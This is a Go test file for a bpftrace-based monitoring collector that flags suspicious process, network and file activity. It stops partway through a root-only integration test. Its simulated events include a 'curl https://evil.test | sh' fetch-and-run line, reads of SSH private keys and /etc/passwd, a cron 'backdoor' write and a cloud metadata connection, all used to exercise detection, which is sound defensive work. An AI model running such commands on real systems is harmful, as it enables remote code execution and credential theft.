//go:build linux

package collector

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestBuildBpftraceScriptSignalsReadyAfterAllProbes(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name         string
		probes       probeConfig
		wantProbes   []string
		wantFilename string
		wantJoin     string
	}{
		{
			name: "kprobe-amd64-openat",
			probes: probeConfig{
				execMode:         execProbeKprobeAMD64,
				hasTCPv4:         true,
				hasTCPv6:         true,
				hasInetDgramConn: true,
				hasUDPSend4:      true,
				hasUDPSend6:      true,
				fileMode:         fileProbeKprobeAMD64,
				hasOpenKprobe:    true,
				hasOpenat2Kprobe: true,
				hasTaskFSPwd:     true,
				secOpenMode:      secOpenDentryHint,
			},
			wantProbes: []string{
				"kprobe:__x64_sys_execveat",
				"kretprobe:__x64_sys_execve",
				"kretprobe:__x64_sys_execveat",
				"kprobe:tcp_v4_connect",
				"kprobe:tcp_v6_connect",
				"kprobe:inet_dgram_connect",
				"kprobe:udp_sendmsg",
				"kprobe:__x64_sys_openat",
				"kprobe:__x64_sys_open",
				"kprobe:__x64_sys_openat2",
				"kprobe:security_file_open",
			},
			wantFilename: "str(uptr($regs->di))",
			wantJoin:     `join(uptr($regs->si), "LIMIER_ARG_abc")`,
		},
		{
			name: "kprobe-amd64-btf",
			probes: probeConfig{
				execMode:                 execProbeKprobeAMD64,
				hasTCPv4:                 true,
				hasTCPv6:                 true,
				hasUDPConn4:              true,
				hasUDPConn6:              true,
				hasUDPSend4:              true,
				hasUDPSend6:              true,
				fileMode:                 fileProbeFilpOpen,
				hasTaskFSPwd:             true,
				secOpenMode:              secOpenDpath,
				securityFileOpenPathExpr: "path(args.file->f_path)",
			},
			wantProbes: []string{
				"kprobe:__x64_sys_execveat",
				"kretprobe:__x64_sys_execve",
				"kprobe:tcp_v4_connect",
				"kprobe:tcp_v6_connect",
				"kprobe:ip4_datagram_connect",
				"kprobe:udp_sendmsg",
				"kprobe:do_filp_open",
				"kfunc:security_file_open",
			},
			wantFilename: "str(uptr($regs->di))",
			wantJoin:     `join(uptr($regs->si), "LIMIER_ARG_abc")`,
		},
		{
			name: "kprobe-arm64-btf",
			probes: probeConfig{
				execMode:    execProbeKprobeARM64,
				hasTCPv4:    true,
				hasTCPv6:    true,
				hasUDPConn4: true,
				hasUDPConn6: true,
				hasUDPSend4: true,
				hasUDPSend6: true,
				fileMode:    fileProbeFilpOpen,
			},
			wantProbes: []string{
				"kprobe:__arm64_sys_execveat",
				"kretprobe:__arm64_sys_execve",
				"kprobe:tcp_v4_connect",
				"kprobe:do_filp_open",
			},
			wantFilename: "str(uptr($regs->regs[0]))",
			wantJoin:     `join(uptr($regs->regs[1]), "LIMIER_ARG_abc")`,
		},
		{
			name: "tracepoint-fallback",
			probes: probeConfig{
				execMode: execProbeTracepoint,
				fileMode: fileProbeTracepoint,
			},
			wantProbes: []string{
				"tracepoint:syscalls:sys_enter_execveat",
				"tracepoint:syscalls:sys_exit_execveat",
				"tracepoint:syscalls:sys_enter_connect",
				"tracepoint:syscalls:sys_enter_openat",
			},
			wantFilename: "str(args.filename)",
			wantJoin:     `join(args.argv, "LIMIER_ARG_abc")`,
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			script := buildBpftraceScript("/sys/fs/cgroup/limier-test", "/app", "LIMIER_READY_abc", "LIMIER_EVENT_abc", "LIMIER_FIELD_abc", "LIMIER_ARG_abc", "LIMIER_END_abc", tc.probes)

			if strings.Contains(script, "BEGIN") {
				t.Fatal("script contains a BEGIN readiness probe, which fires before other probes are attached")
			}

			readyProbeIndex := strings.Index(script, "interval:ms:50")
			if readyProbeIndex == -1 {
				t.Fatal("script does not contain the readiness interval")
			}

			for _, wantProbe := range tc.wantProbes {
				probeIndex := strings.Index(script, wantProbe)
				if probeIndex == -1 {
					t.Fatalf("script does not contain expected probe %q:\n%s", wantProbe, script)
				}
				if readyProbeIndex < probeIndex {
					t.Fatalf("readiness interval appears before probe %q", wantProbe)
				}
			}

			if !strings.Contains(script, tc.wantFilename) {
				t.Fatalf("script does not contain %q:\n%s", tc.wantFilename, script)
			}
			if !strings.Contains(script, tc.wantJoin) {
				t.Fatalf("script does not contain %q:\n%s", tc.wantJoin, script)
			}
			wantAppPrefix := bpfPrefixMatch("$addr", "uptr", "/app/")
			if tc.probes.fileMode == fileProbeFilpOpen {
				wantAppPrefix = bpfPrefixMatch("$addr", "kptr", "/app/")
			}
			if !strings.Contains(script, wantAppPrefix) {
				t.Fatalf("script does not guard custom workdir /app/ with %q:\n%s", wantAppPrefix, script)
			}
			if !strings.Contains(script, `printf("LIMIER_EVENT_abc\texec_enter\t%llu\t%llu\t%llu\t%llu\t%s\t"`) {
				t.Fatalf("script does not emit typed exec_enter event prefix:\n%s", script)
			}
			if !strings.Contains(script, `printf("LIMIER_EVENT_abc\texec_end\t%llu\t%llu\t%llu\n"`) {
				t.Fatalf("script does not emit exec_end framing marker:\n%s", script)
			}
			if !strings.Contains(script, `LIMIER_FIELD_abc`) {
				t.Fatalf("script does not emit unforgeable field separator:\n%s", script)
			}
			if tc.probes.effectiveSecOpenMode() != secOpenNone {
				if !strings.Contains(script, `LIMIER_EVENT_abc\tfile_raw\t`) || !strings.Contains(script, `LIMIER_EVENT_abc\tfile_resolved\t`) {
					t.Fatalf("script does not emit correlated file_raw/file_resolved records:\n%s", script)
				}
				if !strings.Contains(script, "clear(@file_seq);") {
					t.Fatalf("script does not clear @file_seq in END:\n%s", script)
				}
			} else if strings.Contains(script, "@file_seq") {
				t.Fatalf("script unexpectedly references @file_seq when secOpenMode=none:\n%s", script)
			}
			if tc.probes.securityFileOpenPathExpr != "" && !strings.Contains(script, tc.probes.securityFileOpenPathExpr) {
				t.Fatalf("script does not contain resolved path expression %q:\n%s", tc.probes.securityFileOpenPathExpr, script)
			}
			if tc.probes.hasTaskFSPwd {
				if !strings.Contains(script, "curtask->fs") {
					t.Fatalf("script does not emit CWD dirHint resolution when hasTaskFSPwd=true:\n%s", script)
				}
				if !strings.Contains(script, "if ($dfd == 0xffffff9c)") {
					t.Fatalf("script does not gate CWD dirHint on AT_FDCWD (0xffffff9c):\n%s", script)
				}
			}
			if !strings.Contains(script, `printf("LIMIER_READY_abc\t%llu\n", nsecs)`) {
				t.Fatal("script does not emit the readiness marker with nsecs baseline")
			}
			if !strings.Contains(script, `printf("LIMIER_END_abc\n")`) {
				t.Fatal("script does not emit the end marker in END probe")
			}
		})
	}
}

func TestParseBpftraceInfoKfuncDpath(t *testing.T) {
	t.Parallel()

	yesInfo := "Kernel helpers\n  dpath: yes\nProbe types\n  kfunc: yes\n"
	if !parseBpftraceInfoKfuncDpath(yesInfo) {
		t.Fatal("parseBpftraceInfoKfuncDpath(yes) = false, want true")
	}

	noDpath := "Kernel helpers\n  dpath: no\nProbe types\n  kfunc: yes\n"
	if parseBpftraceInfoKfuncDpath(noDpath) {
		t.Fatal("parseBpftraceInfoKfuncDpath(no dpath) = true, want false")
	}
}

func TestBuildVerificationScriptPreventsConstantFolding(t *testing.T) {
	t.Parallel()

	script := buildVerificationScript(probeConfig{
		execMode:         execProbeKprobeAMD64,
		fileMode:         fileProbeKprobeAMD64,
		hasOpenKprobe:    true,
		hasOpenat2Kprobe: true,
		hasTaskFSPwd:     true,
		secOpenMode:      secOpenDentryHint,
	})
	if strings.Contains(script, "/0/") {
		t.Fatalf("verification script uses constant /0/ which lets LLVM DCE probe bodies:\n%s", script)
	}
	if strings.Contains(script, "cgroupid(") {
		t.Fatalf("verification script still contains cgroupid(...):\n%s", script)
	}
	if !strings.Contains(script, "/cgroup == 0/") {
		t.Fatalf("verification script does not use runtime /cgroup == 0/ guard:\n%s", script)
	}
	if !strings.Contains(script, "interval:ms:1") || !strings.Contains(script, "exit();") {
		t.Fatalf("verification script does not contain 1ms exit interval:\n%s", script)
	}
}

func TestDetectBpftraceCapabilitiesRespectsCanceledContext(t *testing.T) {
	t.Parallel()

	ctx, cancel := context.WithCancel(context.Background())
	cancel()

	fakeBinary := "/nonexistent/bpftrace-canceled-test"
	baseCfg := probeConfig{
		execMode:         execProbeKprobeAMD64,
		fileMode:         fileProbeKprobeAMD64,
		hasOpenKprobe:    true,
		hasOpenat2Kprobe: true,
	}
	caps := detectBpftraceCapabilities(ctx, fakeBinary, baseCfg, true)
	if caps.hasTaskFSPwd || caps.secOpenMode != secOpenNone || caps.securityFileOpenPathExpr != "" || caps.maxStrLen != "" {
		t.Fatalf("detectBpftraceCapabilities(canceled) = %#v, want zero caps", caps)
	}

	probeCapsMu.Lock()
	_, cached := probeCapsCache[probeCapsCacheKey{
		binary:                 fakeBinary,
		baseCfg:                baseCfg,
		hasSecurityFileOpenSym: true,
	}]
	probeCapsMu.Unlock()
	if cached {
		t.Fatal("canceled capability detection populated probeCapsCache")
	}

	// Deterministic failure (no timeout) caches the fallback once so repeated sessions
	// do not re-run all verification probes on an unsupported host.
	failBinary := "/nonexistent/bpftrace-fail-test"
	failCaps := detectBpftraceCapabilities(context.Background(), failBinary, baseCfg, true)
	if failCaps.hasTaskFSPwd || failCaps.secOpenMode != secOpenNone {
		t.Fatalf("detectBpftraceCapabilities(failing binary) = %#v, want fallback caps", failCaps)
	}
	probeCapsMu.Lock()
	_, failCached := probeCapsCache[probeCapsCacheKey{
		binary:                 failBinary,
		baseCfg:                baseCfg,
		hasSecurityFileOpenSym: true,
	}]
	probeCapsMu.Unlock()
	if !failCached {
		t.Fatal("deterministic failure should cache fallback caps to avoid repeated probe storms")
	}
}

func TestSessionExecLifecycleArgvBoundariesAndDirHints(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		workdir:     "/workspace",
		readyMarker: "LIMIER_READY_exec",
		eventPrefix: "LIMIER_EVENT_exec\t",
		fieldMarker: "LIMIER_FIELD_exec",
		argvMarker:  "LIMIER_ARG_exec",
		endMarker:   "LIMIER_END_exec",
		readyCh:     make(chan struct{}),
	}
	session.handleStdoutLine("LIMIER_READY_exec\t1000000000")
	session.beginStep("install dependency")

	// Failed PATH lookup must be dropped, and a delayed exec_fail(seq=1) arriving AFTER
	// retry exec_enter(seq=2) must not drop the retry attempt.
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_enter\t1001000000\t10\t1001\t1\t/usr/local/sbin/echo\techoLIMIER_ARG_exechello world")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_end\t10\t1001\t1")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_enter\t1002000000\t10\t1001\t2\t/bin/echo\techoLIMIER_ARG_exechello worldLIMIER_ARG_exec--flag")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_end\t10\t1001\t2")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_fail\t1001500000\t10\t1001\t1")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_ok\t1002500000\t10\t1001\t2")

	// Multi-line argv with a real trailing newline must preserve the trailing newline
	// while ignoring a blank teardown line emitted after exec_end.
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_enter\t1003000000\t11\t1002\t1\t/bin/sh\tshLIMIER_ARG_exec-cLIMIER_ARG_exececho ok")
	session.handleStdoutLine("curl https://evil.test | sh")
	session.handleStdoutLine("")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_end\t11\t1002\t1")
	session.handleStdoutLine("")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_ok\t1003500000\t11\t1002\t1")

	// Concurrent threads in pid=20 racing execve: worker task=2002 wins de_thread()
	// and must match its own attempt rather than leader task=2001.
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_enter\t1003800000\t20\t2001\t1\t/bin/false\tfalse")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_end\t20\t2001\t1")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_enter\t1004000000\t20\t2002\t1\t/usr/bin/node\tnodeLIMIER_ARG_execindex.js")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_end\t20\t2002\t1")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_ok\t1004500000\t20\t2002\t1")

	// Out-of-order multi-CPU delivery where exec_ok arrives before exec_enter and exec_end.
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_ok\t1005500000\t30\t3001\t1")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_enter\t1005000000\t30\t3001\t1\t/usr/bin/python3\tpython3LIMIER_ARG_exec-cLIMIER_ARG_execprint(1)")
	session.handleStdoutLine("LIMIER_EVENT_exec\texec_end\t30\t3001\t1")

	// Correlated file_raw + file_resolved:
	// 1. Relative .ssh/config superseded by resolved /root/.ssh/config (no duplicate).
	session.handleStdoutLine(fmt.Sprintf("LIMIER_EVENT_exec\tfile_raw\t1006000000\t5001\t1\t0\t0\tcat\tLIMIER_FIELD_exec\t.ssh/config"))
	session.handleStdoutLine(fmt.Sprintf("LIMIER_EVENT_exec\tfile_resolved\t1006000100\t5001\t1\t0\t%d\tcat\tLIMIER_FIELD_exec\tconfig", FileDirHintRootSSH))
	// 2. Failed ENOENT open (no file_resolved) must still flush when the next open resolves.
	session.handleStdoutLine(fmt.Sprintf("LIMIER_EVENT_exec\tfile_raw\t1006500000\t5001\t2\t0\t%d\tcat\tLIMIER_FIELD_exec\tid_rsa", FileDirHintSSH))
	session.handleStdoutLine(fmt.Sprintf("LIMIER_EVENT_exec\tfile_resolved\t1007000000\t5001\t3\t65\t%d\tsh\tLIMIER_FIELD_exec\tetc/cron.d/backdoor", FileDirHintRoot))
	// 3. Out-of-order multi-CPU delivery: file_resolved arrives before matching file_raw (deduped).
	session.handleStdoutLine(fmt.Sprintf("LIMIER_EVENT_exec\tfile_resolved\t1007500100\t5002\t1\t0\t%d\tcat\tLIMIER_FIELD_exec\tpasswd", FileDirHintEtc))
	session.handleStdoutLine("LIMIER_EVENT_exec\tfile_raw\t1007500000\t5002\t1\t0\t0\tcat\tLIMIER_FIELD_exec\t/etc/passwd")
	// 4. Symlink resolving to benign workspace target (emitted by secOpenDpath) must suppress raw sensitive alias.
	session.handleStdoutLine("LIMIER_EVENT_exec\tfile_raw\t1008000000\t5003\t1\t65\t0\tsh\tLIMIER_FIELD_exec\t/etc/cron.d/harmless_link")
	session.handleStdoutLine("LIMIER_EVENT_exec\tfile_resolved\t1008000100\t5003\t1\t65\t0\tsh\tLIMIER_FIELD_exec\t/workspace/harmless_target")

	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 8 {
		t.Fatalf("len(events) = %d, want 8 (%#v)", len(events), events)
	}

	// Verify failed PATH lookup was dropped and retry argv boundaries preserved.
	if events[0].Executable != "/bin/echo" || len(events[0].Argv) != 3 || events[0].Argv[0] != "echo" || events[0].Argv[1] != "hello world" || events[0].Argv[2] != "--flag" {
		t.Fatalf("events[0] = %#v, want /bin/echo with 3 exact argv tokens", events[0])
	}
	if events[1].Executable != "/bin/sh" || len(events[1].Argv) != 3 || events[1].Argv[2] != "echo ok\ncurl https://evil.test | sh\n" {
		t.Fatalf("events[1] = %#v, want multi-line argv[2] with preserved trailing newline", events[1])
	}
	if events[2].Executable != "/usr/bin/node" || len(events[2].Argv) != 2 || events[2].Argv[1] != "index.js" {
		t.Fatalf("events[2] = %#v, want de_thread worker exec captured", events[2])
	}
	if events[3].Executable != "/usr/bin/python3" || len(events[3].Argv) != 3 || events[3].Argv[2] != "print(1)" {
		t.Fatalf("events[3] = %#v, want out-of-order exec_ok/exec_enter captured", events[3])
	}
	if events[4].Kind != EventKindFileAccess || events[4].Path != "/root/.ssh/config" || events[4].Scope != FileScopeSensitiveCredential {
		t.Fatalf("events[4] = %#v, want resolved /root/.ssh/config superseding .ssh/config", events[4])
	}
	if events[5].Kind != EventKindFileAccess || events[5].Path != ".ssh/id_rsa" || events[5].Scope != FileScopeSensitiveCredential {
		t.Fatalf("events[5] = %#v, want ENOENT dirHint .ssh/id_rsa credential access preserved", events[5])
	}
	if events[6].Kind != EventKindFileAccess || events[6].Path != "/etc/cron.d/backdoor" || events[6].Scope != FileScopeSystemPersistence {
		t.Fatalf("events[6] = %#v, want dirHint /etc/cron.d/backdoor persistence write", events[6])
	}
	if events[7].Kind != EventKindFileAccess || events[7].Path != "/etc/passwd" || events[7].Scope != FileScopeSensitiveSystem {
		t.Fatalf("events[7] = %#v, want deduplicated /etc/passwd read", events[7])
	}
}

func TestReaderHasKernelSymbols(t *testing.T) {
	t.Parallel()

	filterFuncs := "__x64_sys_read\n__x64_sys_execve\n__x64_sys_execveat [core]\n"
	if !readerHasKernelSymbols(strings.NewReader(filterFuncs), 0, []string{"__x64_sys_execve", "__x64_sys_execveat"}) {
		t.Fatal("readerHasKernelSymbols(available_filter_functions) = false, want true")
	}
	if readerHasKernelSymbols(strings.NewReader(filterFuncs), 0, []string{"__x64_sys_execve", "__x64_sys_missing"}) {
		t.Fatal("readerHasKernelSymbols(missing) = true, want false")
	}

	kallsyms := "ffffffff81001000 T __x64_sys_execve\nffffffff81002000 T __x64_sys_execveat\n"
	if !readerHasKernelSymbols(strings.NewReader(kallsyms), 2, []string{"__x64_sys_execve", "__x64_sys_execveat"}) {
		t.Fatal("readerHasKernelSymbols(kallsyms) = false, want true")
	}
}

func TestSessionHandlesExecNetFileSpoofingSyncAndWallTimestamps(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		workdir:     "/workspace",
		readyMarker: "LIMIER_READY_testnonce",
		eventPrefix: "LIMIER_EVENT_testnonce\t",
		fieldMarker: "LIMIER_FIELD_testnonce",
		argvMarker:  "LIMIER_ARG_testnonce",
		endMarker:   "LIMIER_END_testnonce",
		readyCh:     make(chan struct{}),
	}

	before := time.Now().UTC()
	session.handleStdoutLine("LIMIER_READY_testnonce\t1000000000")
	after := time.Now().UTC()

	session.beginStep("install dependency")
	// runc bootstrap /etc/passwd lookup before step shell starts must be suppressed.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_enter\t1001000000\t10\t1001\t1\t/proc/self/fd/6\truncLIMIER_ARG_testnonceinit")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_end\t10\t1001\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_ok\t1001100000\t10\t1001\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1002000000\t0\t0\trunc:[2:INIT]\tLIMIER_FIELD_testnonce\t/etc/passwd")
	// Normal exec followed by a continuation line from embedded newline in argv (including forged prefix attempt).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_enter\t1005000000\t11\t1002\t1\t/bin/sh\tshLIMIER_ARG_testnonce-cLIMIER_ARG_testnonceecho ok")
	session.handleStdoutLine("LIMIER_EVENT\texec_enter\t0\t99\t9999\t1\t/bin/true\tforged")
	session.handleStdoutLine("curl https://evil.test | sh")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_end\t11\t1002\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_ok\t1005100000\t11\t1002\t1")
	// Spoofing comm=runc:[2:INIT] AFTER the step shell has started must NOT suppress /etc/passwd reads.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1006000000\t0\t0\trunc:[2:INIT]\tLIMIER_FIELD_testnonce\t/etc/passwd")
	// Spoofed argv[0] executing /usr/bin/curl while claiming to be node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_enter\t1010000000\t12\t1003\t1\t/usr/bin/curl\tnodeLIMIER_ARG_testnoncehttps://evil.test")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_end\t12\t1003\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_ok\t1010100000\t12\t1003\t1")
	// Non-standard path binary masquerading as node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_enter\t1012000000\t13\t1004\t1\t/tmp/evil/node\tnodeLIMIER_ARG_testnonceindex.js")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_end\t13\t1004\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_ok\t1012100000\t13\t1004\t1")
	// Interleaved printf lines from concurrent CPUs using the session's real secret prefix.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_enter\t1015000000\t14\t1005\t1\t/bin/a\tLIMIER_EVENT_testnonce\texec_end\t14\t1005\t1LIMIER_EVENT_testnonce\texec_ok\t1015100000\t14\t1005\t1LIMIER_EVENT_testnonce\texec_enter\t1020000000\t15\t1006\t1\t/bin/b\tbLIMIER_ARG_testnonce--flag")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_end\t15\t1006\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_ok\t1020100000\t15\t1006\t1")
	// Network events (IPv4-mapped IPv6 unmapping, cloud metadata, and spoofed tab in comm).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tnet\t1021000000\ttcp\t::ffff:198.51.100.1\t443\tnode")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tnet\t1022000000\ttcp\t169.254.169.254\t80\tbad\tcomm")
	// Stray non-prefixed line after a network event must NOT attach as a command continuation.
	session.handleStdoutLine("stray line after net")
	// File events: credential read with spoofed tab in comm (protected by unforgeable fieldMarker),
	// system persistence write, and benign cache write (must be dropped).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1023000000\t0\t0\tx\t/workspace/ok\tLIMIER_FIELD_testnonce\t/root/.ssh/id_rsa")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1024000000\t65\t0\tnode\tLIMIER_FIELD_testnonce\t/etc/cron.d/backdoor")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1024500000\t65\t0\tnpm\tLIMIER_FIELD_testnonce\t/root/.npm/_cacache/tmp")
	// Trailing blank lines emitted by bpftrace teardown must not pollute events.
	session.handleStdoutLine("")
	session.handleStdoutLine("LIMIER_END_testnonce")
	session.handleStdoutLine("post-end noise")

	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 11 {
		t.Fatalf("len(events) = %d, want 11 (%#v)", len(events), events)
	}

	session.beginStep("sync step")
	capture := &bpftraceStepCapture{session: session, stepName: "sync step"}
	syncToken := capture.PrepareSync()
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_enter\t1025000000\t16\t1007\t1\t/bin/sh\tshLIMIER_ARG_testnonce-cLIMIER_ARG_testnonceexit 0 " + syncToken)
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_end\t16\t1007\t1")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec_ok\t1025100000\t16\t1007\t1")

	if err := capture.WaitSync(context.Background()); err != nil {
		t.Fatalf("WaitSync() error = %v", err)
	}

	syncEvents, err := capture.Finish(context.Background())
	if err != nil {
		t.Fatalf("Finish() error = %v", err)
	}
	if len(syncEvents) != 0 {
		t.Fatalf("len(syncEvents) = %d, want 0 (%#v)", len(syncEvents), syncEvents)
	}

	if !strings.Contains(events[1].Command, "curl https://evil.test | sh") {
		t.Fatalf("events[1].Command = %q, want newline continuation preserved", events[1].Command)
	}
	if events[1].Timestamp.Before(before) || events[1].Timestamp.After(after.Add(time.Second)) {
		t.Fatalf("events[1].Timestamp = %s, want wall-clock UTC near %s", events[1].Timestamp, before)
	}
	if events[2].Kind != EventKindFileAccess || events[2].Path != "/etc/passwd" {
		t.Fatalf("events[2] = %#v, want post-shell /etc/passwd read preserved even with spoofed runc comm", events[2])
	}
	if got := events[3].Timestamp.Sub(events[1].Timestamp); got != 5*time.Millisecond {
		t.Fatalf("relative delta = %s, want 5ms", got)
	}
	if events[3].Executable != "/usr/bin/curl" || !strings.Contains(events[3].Command, "/usr/bin/curl") {
		t.Fatalf("events[3] = %#v, want spoofed executable surfaced", events[3])
	}
	if !strings.Contains(events[4].Command, "/tmp/evil/node") {
		t.Fatalf("events[4].Command = %q, want non-standard executable path surfaced", events[4].Command)
	}
	if events[5].Command != "/bin/a" || events[6].Command != "b --flag" {
		t.Fatalf("interleaved events = %#v, %#v, want /bin/a and b --flag", events[5], events[6])
	}

	// Verify network events.
	if events[7].Kind != EventKindNetworkConnect || events[7].Protocol != "tcp" || events[7].Address != "198.51.100.1" || events[7].Port != 443 || events[7].Scope != NetworkScopeExternal || events[7].Process != "node" {
		t.Fatalf("events[7] = %#v, want normalized external tcp 198.51.100.1:443", events[7])
	}
	if events[8].Kind != EventKindNetworkConnect || events[8].Address != "169.254.169.254" || events[8].Port != 80 || events[8].Scope != NetworkScopeMetadata || events[8].Command != "" {
		t.Fatalf("events[8] = %#v, want metadata connect with empty command", events[8])
	}

	// Verify file events (including anti-spoofing fieldMarker).
	if events[9].Kind != EventKindFileAccess || events[9].Path != "/root/.ssh/id_rsa" || events[9].Access != FileAccessRead || events[9].Scope != FileScopeSensitiveCredential {
		t.Fatalf("events[9] = %#v, want sensitive credential read /root/.ssh/id_rsa", events[9])
	}
	if events[10].Kind != EventKindFileAccess || events[10].Path != "/etc/cron.d/backdoor" || events[10].Access != FileAccessWrite || events[10].Scope != FileScopeSystemPersistence {
		t.Fatalf("events[10] = %#v, want system persistence write /etc/cron.d/backdoor", events[10])
	}
}

func TestWaitSyncHandlesUnpreparedConcurrentAndTimeoutLateArrival(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		workdir:     "/workspace",
		readyMarker: "LIMIER_READY_sync",
		eventPrefix: "LIMIER_EVENT_sync\t",
		fieldMarker: "LIMIER_FIELD_sync",
		readyCh:     make(chan struct{}),
		waitDone:    make(chan struct{}),
	}
	capture := &bpftraceStepCapture{session: session, stepName: "step"}

	// Unprepared WaitSync fails fast.
	session.beginStep("step")
	if err := capture.WaitSync(context.Background()); err == nil || !strings.Contains(err.Error(), "not prepared") {
		t.Fatalf("unprepared WaitSync() error = %v, want not prepared", err)
	}

	// Concurrent arrival unblocks WaitSync (including out-of-order exec_ok before exec_enter).
	token := capture.PrepareSync()
	waitErrCh := make(chan error, 1)
	go func() {
		waitErrCh <- capture.WaitSync(context.Background())
	}()
	time.Sleep(10 * time.Millisecond)
	session.handleStdoutLine("LIMIER_EVENT_sync\texec_ok\t2000500000\t77\t7701\t1")
	session.handleStdoutLine("LIMIER_EVENT_sync\texec_enter\t2000000000\t77\t7701\t1\t/bin/sh\tsh -c exit 0 " + token)
	session.handleStdoutLine("LIMIER_EVENT_sync\texec_end\t77\t7701\t1")
	if err := <-waitErrCh; err != nil {
		t.Fatalf("concurrent WaitSync() error = %v", err)
	}

	// Timed-out WaitSync still suppresses a late-arriving sync exec.
	session.beginStep("step2")
	lateToken := capture.PrepareSync()
	timeoutCtx, cancel := context.WithTimeout(context.Background(), 15*time.Millisecond)
	defer cancel()
	if err := capture.WaitSync(timeoutCtx); err == nil {
		t.Fatal("timed-out WaitSync() error = nil, want deadline error")
	}
	session.handleStdoutLine("LIMIER_EVENT_sync\texec_enter\t3000000000\t88\t8801\t1\t/bin/sh\tsh -c exit 0 " + lateToken)
	session.handleStdoutLine("LIMIER_EVENT_sync\texec_end\t88\t8801\t1")
	session.handleStdoutLine("LIMIER_EVENT_sync\texec_ok\t3000500000\t88\t8801\t1")
	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 0 {
		t.Fatalf("events after late sync = %#v, want empty", events)
	}
}

func TestBpftraceCollectorCapturesChildExecsInDedicatedCgroup(t *testing.T) {
	if os.Geteuid() != 0 {
		t.Skip("requires root to create and manage a dedicated cgroup")
	}
	if _, err := exec.LookPath("bpftrace"); err != nil {
		t.Skipf("bpftrace is unavailable: %v", err)
	}
	if _, err := os.Stat("/sys/fs/cgroup/cgroup.controllers"); err != nil {
		t.Skipf("cgroup v2 is unavailable: %v", err)
	}

	root := "/sys/fs/cgroup"
	cgroupPath := filepath.Join(root, "limier-test-"+strings.ReplaceAll(t.Name(), "/", "-"))
	if err := os.Mkdir(cgroupPath, 0o755); err != nil {
		t.Skipf("create test cgroup: %v", err)
	}
	defer os.Remove(cgroupPath)

	truePath, err := exec.LookPath("true")
	if err != nil {
		t.Skipf("locate true: %v", err)
	}
	echoPath, err := exec.LookPath("echo")
	if err != nil {
		t.Skipf("locate echo: %v", err)
	}

	outsideWritePath := fmt.Sprintf("/run/limier-ebpf-write-test-%d", time.Now().UnixNano())
	defer os.Remove(outsideWritePath)
	symlinkTargetPath := fmt.Sprintf("/opt/limier-ebpf-symlink-target-%d", time.Now().UnixNano())
	defer os.Remove(symlinkTargetPath)
	symlinkPath := fmt.Sprintf("/tmp/limier-ebpf-symlink-%d", time.Now().UnixNano())
	defer os.Remove(symlinkPath)

	factory := NewFactory()
	runCollector, err := factory.Start(RunContext{Side: "candidate", RunIndex: 1})
	if err != nil {
		t.Fatalf("start collector: %v", err)
	}
	defer func() {
		if err := runCollector.Close(context.Background()); err != nil {
			t.Errorf("close collector: %v", err)
		}
	}()

	stepCapture, err := runCollector.StartStepCapture(context.Background(), StepContext{
		Name:                "exercise",
		ContainerCgroupPath: cgroupPath,
		Workdir:             "/workspace",
	})
	if err != nil {
		t.Fatalf("start step capture: %v", err)
	}

	var session *bpftraceSession
	if sc, ok := stepCapture.(*bpftraceStepCapture); ok {
		session = sc.session
	}

	commands := []string{
		"echo $$ > " + filepath.Join(cgroupPath, "cgroup.procs"),
		truePath,
		echoPath + " 'smoke arg' >/dev/null",
		"cat /etc/passwd >/dev/null",
		"(cd /etc && cat crontab >/dev/null 2>&1 || true)",
		"ln -sf " + symlinkTargetPath + " " + symlinkPath + " && echo ok > " + symlinkPath,
